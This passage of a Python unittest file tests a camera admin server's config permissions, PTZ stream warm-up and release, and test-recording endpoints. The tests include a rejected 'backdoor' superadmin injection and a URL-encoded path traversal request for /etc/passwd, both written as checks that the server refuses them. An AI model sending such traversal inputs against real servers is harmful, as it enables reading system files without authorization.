                            "password_hash": hash_password("rootpw"),
                        },
                        "backdoor": {
                            "role": "superadmin",
                            "password": "hunter2",
                        },
                    },
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {root_token}"},
        )

        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json["rejected_new_users"], ["backdoor"])
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertNotIn("backdoor", updated_data_yaml["users"])

    def test_admin_role_cannot_save_full_config_via_put(self):
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": [],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")
        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "global": self.test_config_data["global"],
                    "cameras": self.test_config_data["cameras"],
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(response.status_code, 403)

    @patch("os.kill")
    def test_reload_config_success(self, mock_kill):
        # Ensure PID file exists and has a valid PID
        with open(self.temp_pid_file.name, "w") as f:
            f.write("12345")  # Dummy PID
        flask_app.config["FENETRE_PID_FILE_PATH"] = (
            self.temp_pid_file.name
        )  # Ensure app uses this

        response = self.app.post("/config/reload")
        self.assertEqual(response.status_code, 200)
        self.assertIn("Reload signal sent to process 12345", response.json["message"])
        mock_kill.assert_called_once_with(12345, signal.SIGHUP)

    @patch("os.kill")
    def test_reload_config_pid_file_not_found(self, mock_kill):
        flask_app.config["FENETRE_PID_FILE_PATH"] = "/tmp/non_existent_pid_file.pid"

    @patch("os.kill", side_effect=ProcessLookupError)
    def test_reload_config_process_not_found(self, mock_kill):
        with open(self.temp_pid_file.name, "w") as f:
            f.write("54321")
        flask_app.config["FENETRE_PID_FILE_PATH"] = self.temp_pid_file.name

        response = self.app.post("/config/reload")
        self.assertEqual(response.status_code, 500)
        self.assertIn("Process with PID read from", response.json["error"])
        self.assertIn("not found", response.json["error"])
        mock_kill.assert_called_once_with(54321, signal.SIGHUP)

    @patch("os.kill")
    def test_reload_config_pid_file_empty(self, mock_kill):
        with open(self.temp_pid_file.name, "w") as f:
            f.write("")  # Empty PID file
        flask_app.config["FENETRE_PID_FILE_PATH"] = self.temp_pid_file.name

        response = self.app.post("/config/reload")
        self.assertEqual(response.status_code, 500)
        self.assertIn("PID file is empty", response.json["error"])
        mock_kill.assert_not_called()

    @patch("os.kill")
    def test_reload_config_pid_file_invalid_pid(self, mock_kill):
        with open(self.temp_pid_file.name, "w") as f:
            f.write("not_a_pid")  # Invalid PID
        flask_app.config["FENETRE_PID_FILE_PATH"] = self.temp_pid_file.name

        response = self.app.post("/config/reload")
        self.assertEqual(response.status_code, 500)
        self.assertIn("Invalid PID found", response.json["error"])
        mock_kill.assert_not_called()


class PtzWarmStreamTests(unittest.TestCase):
    """Regression tests for the on-demand PTZ stream warm-up feature: warm
    when a user expands a camera's PTZ controls, release when they collapse
    it (or after the idle sweep notices they're gone), unless a local_rtsp
    recording is using the camera right then.

    go2rtc's PUT /api/preload is not idempotent -- re-adding an
    already-preloaded stream tears down and reopens the connection -- so
    warm_ptz_stream/release_ptz_stream must only call it on a genuine state
    transition. That's what most of these pin down.
    """

    def setUp(self):
        ptz_warm_streams.clear()
        _local_rtsp_recorders.clear()

    def tearDown(self):
        ptz_warm_streams.clear()
        _local_rtsp_recorders.clear()

    def _config(self):
        return {
            "global": {"go2rtc": {"enabled": True, "api_listen": ":1984"}},
            "cameras": {
                "cam1": {"ptz_rtsp_url": "rtsp://admin:secret@camera/ptz"},
            },
        }

    @patch("fenetre.admin_server.requests.put")
    def test_warm_calls_go2rtc_preload_api(self, mock_put):
        mock_put.return_value.status_code = 200
        mock_put.return_value.raise_for_status.return_value = None

        result = warm_ptz_stream(self._config(), "cam1")

        self.assertTrue(result["ok"])
        self.assertIn("cam1", warm_ptz_camera_names())
        mock_put.assert_called_once()
        self.assertEqual(
            mock_put.call_args.args[0], "http://127.0.0.1:1984/api/preload"
        )
        self.assertEqual(
            mock_put.call_args.kwargs["params"],
            {"src": "fenetre_cam1", "video": ""},
        )

    @patch("fenetre.admin_server.requests.put")
    def test_warm_is_a_noop_when_already_warm(self, mock_put):
        mock_put.return_value.status_code = 200
        mock_put.return_value.raise_for_status.return_value = None

        warm_ptz_stream(self._config(), "cam1")
        result = warm_ptz_stream(self._config(), "cam1")

        self.assertTrue(result.get("already_warm"))
        mock_put.assert_called_once()

    @patch("fenetre.admin_server.requests.put")
    def test_warm_skipped_when_go2rtc_disabled(self, mock_put):
        config = self._config()
        config["global"]["go2rtc"]["enabled"] = False

        result = warm_ptz_stream(config, "cam1")

        self.assertFalse(result["ok"])
        self.assertEqual(result["reason"], "go2rtc_disabled")
        mock_put.assert_not_called()

    @patch("fenetre.admin_server.requests.delete")
    @patch("fenetre.admin_server.requests.put")
    def test_release_calls_go2rtc_preload_delete(self, mock_put, mock_delete):
        mock_put.return_value.status_code = 200
        mock_put.return_value.raise_for_status.return_value = None
        mock_delete.return_value.status_code = 200
        warm_ptz_stream(self._config(), "cam1")

        result = release_ptz_stream(self._config(), "cam1")

        self.assertTrue(result["ok"])
        self.assertNotIn("cam1", warm_ptz_camera_names())
        mock_delete.assert_called_once()
        self.assertEqual(
            mock_delete.call_args.args[0], "http://127.0.0.1:1984/api/preload"
        )
        self.assertEqual(
            mock_delete.call_args.kwargs["params"], {"src": "fenetre_cam1"}
        )

    def test_release_is_a_noop_when_not_warm(self):
        result = release_ptz_stream(self._config(), "cam1")

        self.assertTrue(result["ok"])
        self.assertTrue(result.get("already_released"))

    @patch("fenetre.admin_server.requests.delete")
    @patch("fenetre.admin_server.requests.put")
    def test_release_skips_while_local_rtsp_recording_is_active(
        self, mock_put, mock_delete
    ):
        mock_put.return_value.status_code = 200
        mock_put.return_value.raise_for_status.return_value = None
        warm_ptz_stream(self._config(), "cam1")
        running_process = MagicMock()
        running_process.poll.return_value = None
        _local_rtsp_recorders["evt:plan:cam1"] = {
            "process": running_process,
            "camera": "cam1",
        }

        result = release_ptz_stream(self._config(), "cam1")

        self.assertEqual(result.get("skipped"), "recording_in_progress")
        mock_delete.assert_not_called()
        # Still tracked as warm -- the sweep loop will retry once recording
        # actually finishes rather than losing track of it here.
        self.assertIn("cam1", warm_ptz_camera_names())


class ManualRecordingTestEndpointTests(unittest.TestCase):
    """Admin-only manual local_rtsp test-recording tool: trigger a short
    clip, list past test clips, stream one back, delete one -- covering the
    Reolink-SetManualRec-unsupported / Sunba-has-no-recording-API gap where
    there's otherwise no way to test launch recording without a real launch.
    """

    def setUp(self):
        self.app = flask_app.test_client()
        self.app.testing = True
        reset_login_throttle_state()
        self.work_dir = tempfile.mkdtemp()

        self.temp_config_file = tempfile.NamedTemporaryFile(
            mode="w+", delete=False, suffix=".yaml"
        )
        yaml.dump(
            {
                "global": {"work_dir": self.work_dir},
                "cameras": {
                    "Cam One": {"rtsp_url": "rtsp://user:pass@camera.local:554/main"}
                },
            },
            self.temp_config_file,
        )
        self.temp_config_file.close()

        flask_app.config["FENETRE_CONFIG_FILE"] = self.temp_config_file.name
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = False

    def tearDown(self):
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = False
        shutil.rmtree(self.work_dir, ignore_errors=True)
        os.unlink(self.temp_config_file.name)

    def test_start_requires_camera(self):
        response = self.app.post("/api/launches/local_rtsp_test", json={})
        self.assertEqual(response.status_code, 400)

    def test_start_rejects_unknown_camera(self):
        response = self.app.post(
            "/api/launches/local_rtsp_test", json={"camera": "nope"}
        )
        self.assertEqual(response.status_code, 400)
        self.assertFalse(response.json["ok"])

    @patch("fenetre.launch_workflow.subprocess.run")
    def test_start_success_then_list_then_file_then_delete(self, mock_run):
        def fake_run(command, **kwargs):
            with open(command[-1], "wb") as f:
                f.write(b"fake video bytes")
            return MagicMock(returncode=0, stderr="")

        mock_run.side_effect = fake_run

        start = self.app.post(
            "/api/launches/local_rtsp_test",
            json={"camera": "Cam One", "duration_s": 5},
        )
        self.assertEqual(start.status_code, 200)
        self.assertTrue(start.json["ok"])
        filename = start.json["filename"]

        # Must not be reachable under the public launches/ tree.
        self.assertFalse(
            os.path.exists(os.path.join(self.work_dir, "launches", filename))
        )

        listing = self.app.get("/api/launches/local_rtsp_test")
        self.assertEqual(listing.status_code, 200)
        self.assertEqual(len(listing.json["recordings"]), 1)
        self.assertEqual(listing.json["recordings"][0]["camera"], "Cam One")

        fetched = self.app.get(f"/api/launches/local_rtsp_test/file/{filename}")
        self.assertEqual(fetched.status_code, 200)
        self.assertEqual(fetched.data, b"fake video bytes")

        deleted = self.app.delete(f"/api/launches/local_rtsp_test/file/{filename}")
        self.assertEqual(deleted.status_code, 200)
        self.assertTrue(deleted.json["ok"])

        listing_after = self.app.get("/api/launches/local_rtsp_test")
        self.assertEqual(listing_after.json["recordings"], [])

    def test_file_endpoint_rejects_path_traversal(self):
        response = self.app.get(
            "/api/launches/local_rtsp_test/file/..%2F..%2Fetc%2Fpasswd"
        )
        self.assertEqual(response.status_code, 404)

    @patch("fenetre.launch_workflow.subprocess.run")
    def test_admin_role_scoped_to_assigned_camera_for_test_recordings(self, mock_run):
        def fake_run(command, **kwargs):
            with open(command[-1], "wb") as f:
                f.write(b"fake video bytes")
            return MagicMock(returncode=0, stderr="")

        mock_run.side_effect = fake_run

        with open(self.temp_config_file.name, "r") as f:
            config_data = yaml.safe_load(f)
        config_data["cameras"]["Cam Two"] = {
            "rtsp_url": "rtsp://user:pass@camera2.local:554/main"
        }
        config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": ["Cam One"],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")
        auth_header = {"Authorization": f"Basic {admin_token}"}

        # Cannot even start a test recording for a camera not assigned to them.
        denied_start = self.app.post(
            "/api/launches/local_rtsp_test",
            json={"camera": "Cam Two", "duration_s": 5},
            headers=auth_header,
        )
        self.assertEqual(denied_start.status_code, 403)

        # Record clips for both cameras as an unrestricted (auth-disabled)
        # caller, then confirm the admin-role account can only see/reach the
        # one assigned to them.
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = False
        own = self.app.post(
            "/api/launches/local_rtsp_test",
            json={"camera": "Cam One", "duration_s": 5},
        )
        other = self.app.post(
            "/api/launches/local_rtsp_test",
            json={"camera": "Cam Two", "duration_s": 5},
        )
        self.assertTrue(own.json["ok"])
        self.assertTrue(other.json["ok"])
        own_filename = own.json["filename"]
        other_filename = other.json["filename"]
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True

        listing = self.app.get("/api/launches/local_rtsp_test", headers=auth_header)
        self.assertEqual(listing.status_code, 200)
        cameras_seen = {item["camera"] for item in listing.json["recordings"]}
        self.assertEqual(cameras_seen, {"Cam One"})

        allowed_fetch = self.app.get(
            f"/api/launches/local_rtsp_test/file/{own_filename}", headers=auth_header
        )
        self.assertEqual(allowed_fetch.status_code, 200)

        denied_fetch = self.app.get(
            f"/api/launches/local_rtsp_test/file/{other_filename}",
            headers=auth_header,
        )
        self.assertEqual(denied_fetch.status_code, 403)

        denied_delete = self.app.delete(
            f"/api/launches/local_rtsp_test/file/{other_filename}",
            headers=auth_header,
        )
        self.assertEqual(denied_delete.status_code, 403)
        self.assertTrue(
            os.path.exists(os.path.join(self.work_dir, "launch_tests", other_filename))
        )


if __name__ == "__main__":
    unittest.main()
